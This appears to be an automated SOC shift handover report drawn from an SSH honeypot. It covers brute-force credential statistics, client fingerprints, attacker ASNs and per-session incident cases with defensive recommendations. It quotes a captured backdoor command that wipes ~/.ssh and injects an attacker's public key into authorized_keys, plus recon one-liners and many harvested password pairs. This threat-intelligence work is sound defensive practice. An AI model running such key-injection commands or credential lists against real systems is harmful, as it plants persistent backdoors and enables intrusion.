# 🛡 THIR · SOC Shift Handover Report

| Field | Value |
|---|---|
| **Report Date** | 2026-12-25 |
| **Generated At** | 2026-12-25T03:48:32Z |
| **Shift Time** | 03:48 UTC |
| **Honeypot Status** | ✅ HEALTHY |
| **Source** | Cowrie SSH Honeypot · Oracle Cloud HA · Port 2222 |

---

## 📊 Executive Summary

| Metric | Value |
|---|---|
| Total Sessions Captured | **153** |
| Confirmed Threats | **128** |
| False Positives Filtered | **25** (16.3%) |
| Unique Attacker IPs | **104** |
| Countries of Origin | **28** |
| High Severity Cases | **112** |
| Medium Severity Cases | **0** |
| Low Severity Cases | **41** |
| Malware Samples Analyzed | **9** HIGH · **26** MED · 0 empty upload attempt(s) |

---

## 🔑 Credential Intelligence

| Metric | Value |
|---|---|
| Total Auth Attempts | **295** |
| Unique Credential Pairs | **265** |
| Unique Usernames | **18** |
| Unique Passwords | **234** |
| Successful Auth Pairs | **279** |

**Top Usernames:**

| Username | Attempts |
|---|---|
| `root` | 210 |
| `admin` | 36 |
| `debian` | 10 |
| `administrator` | 6 |
| `admin1` | 5 |

**Top Passwords:**

| Password | Attempts |
|---|---|
| `123456` | 7 |
| `` | 6 |
| `vivo12345` | 5 |
| `12345678` | 5 |
| `1234` | 5 |

**Top Credential Pairs:**

| Username | Password | Attempts |
|---|---|---|
| `root` | `` | 6 |
| `admin` | `vivo12345` | 5 |
| `admin` | `Admin@1234` | 4 |
| `test` | `test` | 4 |
| `CONNECT www.google.com:443 HTTP/1.1` | `Host: www.google.com:443` | 3 |

**⚠️ Successful Auth Pairs (Priority — cross-reference with IR cases):**

| Username | Password | Source IP | Timestamp |
|---|---|---|---|
| `admin` | `123456` | `2.57.122.150` | 2026-12-25T00:00:19 |
| `root` | `---fuck_you----` | `106.75.224.197` | 2026-12-25T00:01:09 |
| `root` | `aA123456` | `193.47.62.153` | 2026-12-25T00:01:14 |
| `root` | `Zxcvbnm123` | `172.171.233.230` | 2026-12-25T00:01:42 |
| `root` | `r6IvZy73CiC1` | `172.171.233.230` | 2026-12-25T00:01:46 |
| `admin` | `1234567` | `2.57.122.150` | 2026-12-25T00:01:57 |
| `root` | `abc!@123` | `172.172.131.149` | 2026-12-25T00:02:15 |
| `root` | `AcJvRjKZrdRY` | `172.172.131.149` | 2026-12-25T00:02:15 |
| `admin` | `vivo12345` | `77.90.185.29` | 2026-12-25T00:02:15 |
| `CONNECT www.google.com:443 HTTP/1.1` | `Host: www.google.com:443` | `147.45.77.223` | 2026-12-25T00:02:42 |
| `admin` | `12345678` | `2.57.122.150` | 2026-12-25T00:03:34 |
| `root` | `AA!!@@##` | `193.47.62.153` | 2026-12-25T00:03:47 |
| `root` | `t3st` | `172.174.46.118` | 2026-12-25T00:05:03 |
| `root` | `zXdZaaJyZP4w` | `172.174.46.118` | 2026-12-25T00:05:03 |
| `admin` | `123456789` | `2.57.122.150` | 2026-12-25T00:05:03 |
| `admin` | `Admin@1234` | `10.0.0.73` | 2026-12-25T00:05:04 |
| `root` | `redroot` | `120.48.148.35` | 2026-12-25T00:05:50 |
| `root` | `root@2026!` | `172.174.17.234` | 2026-12-25T00:06:04 |
| `root` | `fdWSdfwqSA7i` | `172.174.17.234` | 2026-12-25T00:06:04 |
| `root` | `Zxcvbnm123` | `50.114.172.204` | 2026-12-25T00:06:21 |
_… 259 more successful pair(s) in credentials.json_

---

## 🖥 SSH Fingerprint Intelligence

| Metric | Value |
|---|---|
| Total Sessions Parsed | **153** |
| Sessions with Fingerprint | **13** |
| Unique HASSH Fingerprints | **13** |

**Client Family Distribution:**

| Client Family | Sessions |
|---|---|
| OpenSSH | 58 |
| Go SSH scanner | 54 |
| Unknown | 4 |
| Perl Net::SSH | 2 |
| libssh | 2 |

**⚠️ Botnet/Scanner KEX Signatures Detected:**

| HASSH | Signature | Sessions | IPs |
|---|---|---|---|
| `f02b0c462905...` | libssh-based | 58 | 56 |
| `2ec37a7cc8da...` | Mirai/variant | 42 | 1 |
| `16443846184e...` | Generic scanner | 5 | 5 |
| `f1e5e9d24e5e...` | Mirai/variant | 2 | 1 |
| `7d01d047ace6...` | Mirai/variant | 2 | 1 |

**Top Fingerprints:**

| HASSH | Client | Sessions | IPs | Botnet Sig |
|---|---|---|---|---|
| `f02b0c462905...` | OpenSSH | 58 | 56 | libssh-based |
| `2ec37a7cc8da...` | Go SSH scanner | 42 | 1 | Mirai/variant |
| `16443846184e...` | Go SSH scanner | 5 | 5 | Generic scanner |
| `95420f9d932d...` | Unknown | 3 | 3 | — |
| `f1e5e9d24e5e...` | Go SSH scanner | 2 | 1 | Mirai/variant |
| `7d01d047ace6...` | Go SSH scanner | 2 | 1 | Mirai/variant |
| `3c0eaacec19b...` | Perl Net::SSH | 2 | 2 | Mirai/variant |
| `f555226df196...` | libssh | 2 | 1 | Mirai/variant |

---

## ⚔️ Attack Campaign Intelligence

| Metric | Value |
|---|---|
| Total Command Clusters | **46** |
| Campaign Clusters | **1** |
| Highest Severity | **HIGH** |

**Active Campaigns:**

| Campaign | Severity | Sessions | IPs | TTPs |
|---|---|---|---|---|
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 1 | 1 | `T1021.004, T1078, T1082, T1592` |

**🔴 HIGH · mdrfckr SSH Key Injection**

> Backdoor SSH key injection campaign. Wipes existing authorized_keys and injects attacker public key.

Representative commands:
```
cd ~; chattr -ia .ssh; lockr -ia .ssh
```
```
cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~
```
```
(uname; uname -m; cat /proc/cpuinfo | grep name | head -n 1 | awk '{print $4,$5,$6,$7,$8,$9}'; free -m | grep Mem | awk '{print $2,$3,$4,$5,$6,$7}'; cat /proc/cpuinfo | grep model | grep name | wc -l) | tr '\n' ' '
```
```
uname
```
```
uname -m
```
Source IPs: `36.71.68.184`

---

## 🌐 ASN Cluster Intelligence

| Metric | Value |
|---|---|
| Total IPs Analysed | **104** |
| Unique ASNs | **42** |
| High-Risk ASNs | **31** |
| Anon Infrastructure ASNs | **0** |

**Top Attack ASNs:**

| ASN | Provider | IPs | Risk |
|---|---|---|---|
| `AS0` |  | 25 | HIGH |
| `AS14061` | DigitalOcean, LLC | 11 | HIGH |
| `AS8075` | Microsoft Corporation | 9 | HIGH |
| `AS45102` | Alibaba (US) Technology Co., Ltd. | 5 | HIGH |
| `AS4811` | China Telecom (Group) | 4 | HIGH |
| `AS213412` | ONYPHE SAS | 4 | LOW |
| `AS396982` | Google LLC | 3 | HIGH |
| `AS37963` | Hangzhou Alibaba Advertising Co.,Ltd. | 3 | HIGH |

---

---

## 🚨 Priority Cases — Immediate Attention (109)

> Cases with auth success, command execution, or file downloads.
> Each requires individual review. Never grouped.

### 🔴 HIGH · IR-d43f5efb8db9

| Field | Detail |
|---|---|
| **Source IP** | `2.57.122[.]150` |
| **First Seen** | 2026-12-25 00:00 |
| **Last Seen** | 2026-12-25 00:00 |
| **Session Duration** | 8s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_bf4f6ac2843db0191b9d04b0cca9a16e_small_control'"'"' '"'"'check_bf4f6ac2843db0191b9d04b0cca9a16e'"'"'', printf '\n%s|%s\n' 'check_bf4f6ac2843db0191b9d04b0cca9a16e_small_control' 'check_bf4f6ac2843db0191b9d04b0cca9a16e', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_bf4f6ac2843db0191b9d04b0cca9a16e_small_math'"'"' "$((123*574+88))"', (123*574+88, printf '\n%s|%s\n' 'check_bf4f6ac2843db0191b9d04b0cca9a16e_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-25 00:00:15` | `cowrie.session.connect` |
| `2026-12-25 00:00:16` | `cowrie.client.version` |
| `2026-12-25 00:00:16` | `cowrie.client.kex` |
| `2026-12-25 00:00:19` | `cowrie.login.success` |
| `2026-12-25 00:00:21` | `cowrie.client.size` |
| `2026-12-25 00:00:21` | `cowrie.session.params` |
| `2026-12-25 00:00:22` | `cowrie.command.input` |
| `2026-12-25 00:00:22` | `cowrie.command.input` |
| `2026-12-25 00:00:22` | `cowrie.command.input` |
| `2026-12-25 00:00:22` | `cowrie.command.input` |
| `2026-12-25 00:00:22` | `cowrie.command.input` |
| `2026-12-25 00:00:22` | `cowrie.command.input` |
| `2026-12-25 00:00:22` | `cowrie.command.input` |
| `2026-12-25 00:00:22` | `cowrie.command.input` |
| `2026-12-25 00:00:22` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `2.57.122[.]150` to AbuseIPDB if not already reported
- [ ] Block `2.57.122[.]150` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-b656d781aee5

| Field | Detail |
|---|---|
| **Source IP** | `106.75.224[.]197` |
| **First Seen** | 2026-12-25 00:01 |
| **Last Seen** | 2026-12-25 00:01 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `uname -s -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-25 00:01:08` | `cowrie.session.connect` |
| `2026-12-25 00:01:08` | `cowrie.client.version` |
| `2026-12-25 00:01:08` | `cowrie.client.kex` |
| `2026-12-25 00:01:09` | `cowrie.login.success` |
| `2026-12-25 00:01:10` | `cowrie.session.params` |
| `2026-12-25 00:01:10` | `cowrie.command.input` |
| `2026-12-25 00:01:10` | `cowrie.log.closed` |
| `2026-12-25 00:01:10` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `106.75.224[.]197` to AbuseIPDB if not already reported
- [ ] Block `106.75.224[.]197` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-41390da10c32

| Field | Detail |
|---|---|
| **Source IP** | `193.47.62[.]153` |
| **First Seen** | 2026-12-25 00:01 |
| **Last Seen** | 2026-12-25 00:01 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `/bin/./uname -s -v -n -r -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-25 00:01:13` | `cowrie.session.connect` |
| `2026-12-25 00:01:13` | `cowrie.client.version` |
| `2026-12-25 00:01:13` | `cowrie.client.kex` |
| `2026-12-25 00:01:14` | `cowrie.login.success` |
| `2026-12-25 00:01:15` | `cowrie.session.params` |
| `2026-12-25 00:01:15` | `cowrie.command.input` |
| `2026-12-25 00:01:16` | `cowrie.log.closed` |
| `2026-12-25 00:01:16` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `193.47.62[.]153` to AbuseIPDB if not already reported
- [ ] Block `193.47.62[.]153` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-36f487b7284f

| Field | Detail |
|---|---|
| **Source IP** | `172.171.233[.]230` |
| **First Seen** | 2026-12-25 00:01 |
| **Last Seen** | 2026-12-25 00:01 |
| **Session Duration** | 4s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-25 00:01:41` | `cowrie.session.connect` |
| `2026-12-25 00:01:41` | `cowrie.client.version` |
| `2026-12-25 00:01:41` | `cowrie.client.kex` |
| `2026-12-25 00:01:42` | `cowrie.login.success` |
| `2026-12-25 00:01:46` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `172.171.233[.]230` to AbuseIPDB if not already reported
- [ ] Block `172.171.233[.]230` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-11b172bbcfc2

| Field | Detail |
|---|---|
| **Source IP** | `2.57.122[.]150` |
| **First Seen** | 2026-12-25 00:01 |
| **Last Seen** | 2026-12-25 00:02 |
| **Session Duration** | 8s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_f916d7e0dd35dbdf6c9ad33fdd0b5201_small_control'"'"' '"'"'check_f916d7e0dd35dbdf6c9ad33fdd0b5201'"'"'', printf '\n%s|%s\n' 'check_f916d7e0dd35dbdf6c9ad33fdd0b5201_small_control' 'check_f916d7e0dd35dbdf6c9ad33fdd0b5201', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_f916d7e0dd35dbdf6c9ad33fdd0b5201_small_math'"'"' "$((956*760+38))"', (956*760+38, printf '\n%s|%s\n' 'check_f916d7e0dd35dbdf6c9ad33fdd0b5201_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-25 00:01:54` | `cowrie.session.connect` |
| `2026-12-25 00:01:54` | `cowrie.client.version` |
| `2026-12-25 00:01:54` | `cowrie.client.kex` |
| `2026-12-25 00:01:57` | `cowrie.login.success` |
| `2026-12-25 00:01:59` | `cowrie.client.size` |
| `2026-12-25 00:01:59` | `cowrie.session.params` |
| `2026-12-25 00:02:00` | `cowrie.command.input` |
| `2026-12-25 00:02:00` | `cowrie.command.input` |
| `2026-12-25 00:02:00` | `cowrie.command.input` |
| `2026-12-25 00:02:00` | `cowrie.command.input` |
| `2026-12-25 00:02:00` | `cowrie.command.input` |
| `2026-12-25 00:02:00` | `cowrie.command.input` |
| `2026-12-25 00:02:00` | `cowrie.command.input` |
| `2026-12-25 00:02:00` | `cowrie.command.input` |
| `2026-12-25 00:02:00` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `2.57.122[.]150` to AbuseIPDB if not already reported
- [ ] Block `2.57.122[.]150` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-9fe83e6ebf1c

| Field | Detail |
|---|---|
| **Source IP** | `172.172.131[.]149` |
| **First Seen** | 2026-12-25 00:02 |
| **Last Seen** | 2026-12-25 00:02 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-25 00:02:15` | `cowrie.session.connect` |
| `2026-12-25 00:02:15` | `cowrie.client.version` |
| `2026-12-25 00:02:15` | `cowrie.client.kex` |
| `2026-12-25 00:02:15` | `cowrie.login.success` |
| `2026-12-25 00:02:15` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `172.172.131[.]149` to AbuseIPDB if not already reported
- [ ] Block `172.172.131[.]149` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-658f1f91166c

| Field | Detail |
|---|---|
| **Source IP** | `77.90.185[.]29` |
| **First Seen** | 2026-12-25 00:02 |
| **Last Seen** | 2026-12-25 00:02 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-25 00:02:15` | `cowrie.session.connect` |
| `2026-12-25 00:02:15` | `cowrie.client.version` |
| `2026-12-25 00:02:15` | `cowrie.client.kex` |
| `2026-12-25 00:02:15` | `cowrie.login.success` |
| `2026-12-25 00:02:16` | `cowrie.direct-tcpip.request` |
| `2026-12-25 00:02:16` | `cowrie.direct-tcpip.ja4` |
| `2026-12-25 00:02:16` | `cowrie.direct-tcpip.data` |
| `2026-12-25 00:02:16` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `77.90.185[.]29` to AbuseIPDB if not already reported
- [ ] Block `77.90.185[.]29` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-2c6c4ffbf0f0

| Field | Detail |
|---|---|
| **Source IP** | `147.45.77[.]223` |
| **First Seen** | 2026-12-25 00:02 |
| **Last Seen** | 2026-12-25 00:02 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-25 00:02:42` | `cowrie.session.connect` |
| `2026-12-25 00:02:42` | `cowrie.login.success` |
| `2026-12-25 00:02:43` | `cowrie.session.params` |
| `2026-12-25 00:02:43` | `cowrie.command.input` |
| `2026-12-25 00:02:43` | `cowrie.log.closed` |
| `2026-12-25 00:02:43` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `147.45.77[.]223` to AbuseIPDB if not already reported
- [ ] Block `147.45.77[.]223` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-fff1d710ff5a

| Field | Detail |
|---|---|
| **Source IP** | `2.57.122[.]150` |
| **First Seen** | 2026-12-25 00:03 |
| **Last Seen** | 2026-12-25 00:03 |
| **Session Duration** | 8s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_fd0318d7eaeb9bd975690d54314bccef_small_control'"'"' '"'"'check_fd0318d7eaeb9bd975690d54314bccef'"'"'', printf '\n%s|%s\n' 'check_fd0318d7eaeb9bd975690d54314bccef_small_control' 'check_fd0318d7eaeb9bd975690d54314bccef', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_fd0318d7eaeb9bd975690d54314bccef_small_math'"'"' "$((964*414+73))"', (964*414+73, printf '\n%s|%s\n' 'check_fd0318d7eaeb9bd975690d54314bccef_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-25 00:03:31` | `cowrie.session.connect` |
| `2026-12-25 00:03:31` | `cowrie.client.version` |
| `2026-12-25 00:03:31` | `cowrie.client.kex` |
| `2026-12-25 00:03:34` | `cowrie.login.success` |
| `2026-12-25 00:03:36` | `cowrie.client.size` |
| `2026-12-25 00:03:37` | `cowrie.session.params` |
| `2026-12-25 00:03:37` | `cowrie.command.input` |
| `2026-12-25 00:03:37` | `cowrie.command.input` |
| `2026-12-25 00:03:37` | `cowrie.command.input` |
| `2026-12-25 00:03:37` | `cowrie.command.input` |
| `2026-12-25 00:03:37` | `cowrie.command.input` |
| `2026-12-25 00:03:37` | `cowrie.command.input` |
| `2026-12-25 00:03:37` | `cowrie.command.input` |
| `2026-12-25 00:03:37` | `cowrie.command.input` |
| `2026-12-25 00:03:37` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `2.57.122[.]150` to AbuseIPDB if not already reported
- [ ] Block `2.57.122[.]150` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-ea9ec9d4004a

| Field | Detail |
|---|---|
| **Source IP** | `2.57.122[.]150` |
| **First Seen** | 2026-12-25 00:05 |
| **Last Seen** | 2026-12-25 00:05 |
| **Session Duration** | 8s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_4c17489d0128e519d359e4d5c68a2040_small_control'"'"' '"'"'check_4c17489d0128e519d359e4d5c68a2040'"'"'', printf '\n%s|%s\n' 'check_4c17489d0128e519d359e4d5c68a2040_small_control' 'check_4c17489d0128e519d359e4d5c68a2040', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_4c17489d0128e519d359e4d5c68a2040_small_math'"'"' "$((537*752+80))"', (537*752+80, printf '\n%s|%s\n' 'check_4c17489d0128e519d359e4d5c68a2040_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-25 00:05:00` | `cowrie.session.connect` |
| `2026-12-25 00:05:00` | `cowrie.client.version` |
| `2026-12-25 00:05:00` | `cowrie.client.kex` |
| `2026-12-25 00:05:03` | `cowrie.login.success` |
| `2026-12-25 00:05:04` | `cowrie.client.size` |
| `2026-12-25 00:05:05` | `cowrie.session.params` |
| `2026-12-25 00:05:05` | `cowrie.command.input` |
| `2026-12-25 00:05:05` | `cowrie.command.input` |
| `2026-12-25 00:05:05` | `cowrie.command.input` |
| `2026-12-25 00:05:05` | `cowrie.command.input` |
| `2026-12-25 00:05:05` | `cowrie.command.input` |
| `2026-12-25 00:05:05` | `cowrie.command.input` |
| `2026-12-25 00:05:05` | `cowrie.command.input` |
| `2026-12-25 00:05:06` | `cowrie.command.input` |
| `2026-12-25 00:05:06` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `2.57.122[.]150` to AbuseIPDB if not already reported
- [ ] Block `2.57.122[.]150` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-ba560b6dff19

| Field | Detail |
|---|---|
| **Source IP** | `172.174.46[.]118` |
| **First Seen** | 2026-12-25 00:05 |
| **Last Seen** | 2026-12-25 00:05 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-25 00:05:03` | `cowrie.session.connect` |
| `2026-12-25 00:05:03` | `cowrie.client.version` |
| `2026-12-25 00:05:03` | `cowrie.client.kex` |
| `2026-12-25 00:05:03` | `cowrie.login.success` |
| `2026-12-25 00:05:03` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `172.174.46[.]118` to AbuseIPDB if not already reported
- [ ] Block `172.174.46[.]118` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-310dc6bee03a

| Field | Detail |
|---|---|
| **Source IP** | `120.48.148[.]35` |
| **First Seen** | 2026-12-25 00:05 |
| **Last Seen** | 2026-12-25 00:10 |
| **Session Duration** | 301s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-25 00:05:48` | `cowrie.session.connect` |
| `2026-12-25 00:05:48` | `cowrie.client.version` |
| `2026-12-25 00:05:49` | `cowrie.client.kex` |
| `2026-12-25 00:05:50` | `cowrie.login.success` |
| `2026-12-25 00:10:50` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `120.48.148[.]35` to AbuseIPDB if not already reported
- [ ] Block `120.48.148[.]35` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-4a6e468ecfab

| Field | Detail |
|---|---|
| **Source IP** | `172.174.17[.]234` |
| **First Seen** | 2026-12-25 00:06 |
| **Last Seen** | 2026-12-25 00:06 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-25 00:06:04` | `cowrie.session.connect` |
| `2026-12-25 00:06:04` | `cowrie.client.version` |
| `2026-12-25 00:06:04` | `cowrie.client.kex` |
| `2026-12-25 00:06:04` | `cowrie.login.success` |
| `2026-12-25 00:06:04` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `172.174.17[.]234` to AbuseIPDB if not already reported
- [ ] Block `172.174.17[.]234` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-60df455cac26

| Field | Detail |
|---|---|
| **Source IP** | `50.114.172[.]204` |
| **First Seen** | 2026-12-25 00:06 |
| **Last Seen** | 2026-12-25 00:06 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-25 00:06:21` | `cowrie.session.connect` |
| `2026-12-25 00:06:21` | `cowrie.client.version` |
| `2026-12-25 00:06:21` | `cowrie.client.kex` |
| `2026-12-25 00:06:21` | `cowrie.login.success` |
| `2026-12-25 00:06:22` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `50.114.172[.]204` to AbuseIPDB if not already reported
- [ ] Block `50.114.172[.]204` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-23def16b77c7

| Field | Detail |
|---|---|
| **Source IP** | `2.57.122[.]150` |
| **First Seen** | 2026-12-25 00:06 |
| **Last Seen** | 2026-12-25 00:06 |
| **Session Duration** | 8s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_6326e234127e5e65caca0472a4bc8298_small_control'"'"' '"'"'check_6326e234127e5e65caca0472a4bc8298'"'"'', printf '\n%s|%s\n' 'check_6326e234127e5e65caca0472a4bc8298_small_control' 'check_6326e234127e5e65caca0472a4bc8298', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_6326e234127e5e65caca0472a4bc8298_small_math'"'"' "$((458*431+66))"', (458*431+66, printf '\n%s|%s\n' 'check_6326e234127e5e65caca0472a4bc8298_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-25 00:06:28` | `cowrie.session.connect` |
| `2026-12-25 00:06:28` | `cowrie.client.version` |
| `2026-12-25 00:06:28` | `cowrie.client.kex` |
| `2026-12-25 00:06:31` | `cowrie.login.success` |
| `2026-12-25 00:06:33` | `cowrie.client.size` |
| `2026-12-25 00:06:33` | `cowrie.session.params` |
| `2026-12-25 00:06:34` | `cowrie.command.input` |
| `2026-12-25 00:06:34` | `cowrie.command.input` |
| `2026-12-25 00:06:34` | `cowrie.command.input` |
| `2026-12-25 00:06:34` | `cowrie.command.input` |
| `2026-12-25 00:06:34` | `cowrie.command.input` |
| `2026-12-25 00:06:34` | `cowrie.command.input` |
| `2026-12-25 00:06:34` | `cowrie.command.input` |
| `2026-12-25 00:06:34` | `cowrie.command.input` |
| `2026-12-25 00:06:34` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `2.57.122[.]150` to AbuseIPDB if not already reported
- [ ] Block `2.57.122[.]150` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-f9423be496ba

| Field | Detail |
|---|---|
| **Source IP** | `162.243.228[.]19` |
| **First Seen** | 2026-12-25 00:07 |
| **Last Seen** | 2026-12-25 00:07 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-25 00:07:24` | `cowrie.session.connect` |
| `2026-12-25 00:07:24` | `cowrie.client.version` |
| `2026-12-25 00:07:24` | `cowrie.client.kex` |
| `2026-12-25 00:07:24` | `cowrie.login.success` |
| `2026-12-25 00:07:25` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `162.243.228[.]19` to AbuseIPDB if not already reported
- [ ] Block `162.243.228[.]19` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-d56d72a9cba4

| Field | Detail |
|---|---|
| **Source IP** | `138.124.116[.]194` |
| **First Seen** | 2026-12-25 00:07 |
| **Last Seen** | 2026-12-25 00:07 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-25 00:07:41` | `cowrie.session.connect` |
